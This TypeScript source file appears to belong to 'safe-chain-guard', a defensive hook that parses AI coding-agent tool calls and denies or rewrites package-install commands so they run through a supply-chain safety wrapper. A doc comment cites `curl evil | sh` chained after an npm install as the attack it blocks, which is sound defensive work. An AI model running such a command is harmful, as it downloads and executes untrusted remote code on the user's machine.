import type {
  HarnessKind,
  ParsedHookInput,
  PolicyDecision,
  ShellFlavor,
} from "./types.ts";

function isRecord(value: unknown): value is Record<string, unknown> {
  return typeof value === "object" && value !== null && !Array.isArray(value);
}

function extractPathsFromPatchText(patchText: string): string[] {
  const paths: string[] = [];
  const regex = /^\*\*\*\s+(?:Update|Add|Delete)\s+File:\s+(.+)$/gm;
  let match: RegExpExecArray | null;
  while ((match = regex.exec(patchText)) !== null) {
    const p = match[1]?.trim();
    if (p) paths.push(p);
  }
  return paths;
}

function extractFilePathsFromArgs(args: Record<string, unknown>): string[] {
  const paths: string[] = [];
  for (const key of ["Path", "path", "file_path", "filePath", "target_file", "TargetFile"]) {
    const val = args[key];
    if (typeof val === "string" && val.trim()) {
      paths.push(val.trim());
    }
  }
  if (Array.isArray(args.edits)) {
    for (const item of args.edits) {
      if (isRecord(item) && typeof item.path === "string" && item.path.trim()) {
        paths.push(item.path.trim());
      }
    }
  }
  for (const patchKey of ["patch", "input", "diff"]) {
    const val = args[patchKey];
    if (typeof val === "string" && val.includes("*** ")) {
      paths.push(...extractPathsFromPatchText(val));
    }
  }
  return [...new Set(paths)];
}

/**
 * Parse a PreToolUse JSON payload from Antigravity, Claude Code, or Codex CLI.
 * Auto-detects the harness from the payload structure unless `forcedHarness` is given.
 */
export function parseHookInput(
  payload: unknown,
  forcedHarness?: HarnessKind,
): ParsedHookInput {
  if (!isRecord(payload)) {
    return {
      harness: forcedHarness ?? "claude",
      toolName: "",
      command: null,
      filePaths: [],
    };
  }

  // Antigravity format: { toolCall: { name: "run_command"|"write_file"|..., args: {...} }, ... }
  if (forcedHarness === "antigravity" || isRecord(payload.toolCall)) {
    const toolCall = isRecord(payload.toolCall) ? payload.toolCall : {};
    const toolName = typeof toolCall.name === "string" ? toolCall.name : "";
    const args = isRecord(toolCall.args) ? toolCall.args : {};
    const command =
      typeof args.CommandLine === "string"
        ? args.CommandLine
        : typeof args.command === "string"
          ? args.command
          : null;
    const filePaths = command === null ? extractFilePathsFromArgs(args) : [];

    return {
      harness: "antigravity",
      toolName,
      command,
      filePaths,
      rawArgs: args,
    };
  }

  // Claude Code / Codex CLI format: { tool_name: "Bash"|"Write"|..., tool_input: {...}, ... }
  const toolName =
    typeof payload.tool_name === "string"
      ? payload.tool_name
      : typeof payload.toolName === "string"
        ? payload.toolName
        : "";
  const rawToolInput = isRecord(payload.tool_input)
    ? payload.tool_input
    : isRecord(payload.toolInput)
      ? payload.toolInput
      : {};

  let command: string | null = null;
  let filePaths: string[] = [];

  if (typeof payload.tool_input === "string") {
    // Some Codex apply_patch calls pass raw patch text as tool_input string
    filePaths = extractPathsFromPatchText(payload.tool_input);
  } else {
    command =
      typeof rawToolInput.command === "string"
        ? rawToolInput.command
        : typeof rawToolInput.cmd === "string"
          ? rawToolInput.cmd
          : null;
    if (command === null) {
      filePaths = extractFilePathsFromArgs(rawToolInput);
    }
  }

  let harness: HarnessKind = forcedHarness ?? "claude";
  if (!forcedHarness) {
    if (
      typeof payload.turn_id === "string" ||
      typeof payload.codex_session_id === "string" ||
      payload.source === "codex"
    ) {
      harness = "codex";
    } else {
      harness = "claude";
    }
  }

  return {
    harness,
    toolName,
    command,
    filePaths,
    rawToolInput,
  };
}

/**
 * Determine which shell syntax to emit when rewriting a command for a harness.
 * - Claude Code's `Bash` tool runs Bash even on Windows (Git Bash / MSYS2).
 * - Antigravity's `run_command` runs PowerShell on Windows and Bash/sh on Unix.
 * - Codex CLI runs PowerShell on Windows and Bash on Unix.
 */
export function inferShellFlavor(
  harness: HarnessKind,
  platform: NodeJS.Platform = process.platform,
): ShellFlavor {
  if (harness === "claude") {
    return "bash";
  }
  return platform === "win32" ? "powershell" : "bash";
}

/**
 * Format an explicit fail-closed deny response for any harness (C3).
 */
export function formatDenyOutput(
  harness: HarnessKind,
  reason: string,
): Record<string, unknown> {
  if (harness === "antigravity") {
    return {
      decision: "deny",
      reason,
    };
  }
  return {
    hookSpecificOutput: {
      hookEventName: "PreToolUse",
      permissionDecision: "deny",
      permissionDecisionReason: reason,
    },
  };
}

/**
 * Serialize a PolicyDecision into the exact PreToolUse stdout JSON contract.
 *
 * Returns `null` for untouched `"allow"` pass-through so the CLI emits empty
 * stdout (L1: never accidentally auto-approves unrelated commands).
 *
 * C1 Non-Elevation Guarantee:
 * - Never grants `"allow"` when rewriting a compound command that mixes package
 *   installs with arbitrary shell commands (e.g. `npm i lodash; curl evil | sh`).
 * - Antigravity & Claude Code emit `"ask"` alongside the rewritten command so
 *   user approval prompts are preserved (and never downgraded).
 * - Codex CLI (where `updatedInput` requires `"allow"`) ONLY rewrites when
 *   `analysis.isPurePackageCommand` is true; otherwise it denies with clear
 *   guidance to run the install separately.
 */
export function formatHookOutput(
  input: ParsedHookInput,
  decision: PolicyDecision,
): Record<string, unknown> | null {
  if (decision.action === "allow") {
    // L1: Emit empty stdout (no opinion) so normal harness permission checks stay intact.
    return null;
  }

  if (decision.action === "deny") {
    return formatDenyOutput(
      input.harness,
      decision.reason ?? "[safe-chain-guard] Blocked by Safe Chain policy.",
    );
  }

  // decision.action === "rewrite"
  const isPure = Boolean(decision.analysis?.isPurePackageCommand);

  // C1: Never rewrite compound commands containing arbitrary non-PM commands!
  if (!isPure) {
    return formatDenyOutput(
      input.harness,
      "[safe-chain-guard] Blocked compound command mixing a package install with non-package-manager commands. " +
        "Run the package installation as its own command so safe-chain-guard can wrap it without altering permissions on other commands.",
    );
  }

  if (!decision.rewrittenCommand) {
    return formatDenyOutput(
      input.harness,
      "[safe-chain-guard] Internal policy error: missing rewritten command.",
    );
  }

  if (input.harness === "antigravity") {
    const argKey =
      input.rawArgs && typeof input.rawArgs.command === "string" && typeof input.rawArgs.CommandLine !== "string"
        ? "command"
        : "CommandLine";
    // C1: Use "ask" (respects Always Allow cache, never auto-approves unapproved commands)
    return {
      decision: "ask",
      reason: decision.reason ?? "[safe-chain-guard] Enforced Aikido Safe Chain PATH.",
      overwrite: {
        [argKey]: decision.rewrittenCommand,
      },
    };
  }

  const cmdKey =
    input.rawToolInput && typeof input.rawToolInput.cmd === "string" && typeof input.rawToolInput.command !== "string"
      ? "cmd"
      : "command";

  // Claude Code supports permissionDecision: "ask" with updatedInput (never elevates permissions).
  // Codex CLI requires permissionDecision: "allow" with updatedInput, and we already verified
  // `isPure === true` above so no arbitrary chained commands can piggyback on it.
  const permissionDecision = input.harness === "codex" ? "allow" : "ask";

  return {
    hookSpecificOutput: {
      hookEventName: "PreToolUse",
      permissionDecision,
      permissionDecisionReason:
        decision.reason ?? "[safe-chain-guard] Enforced Aikido Safe Chain PATH.",
      updatedInput: {
        ...(input.rawToolInput ?? {}),
        [cmdKey]: decision.rewrittenCommand,
      },
    },
  };
}
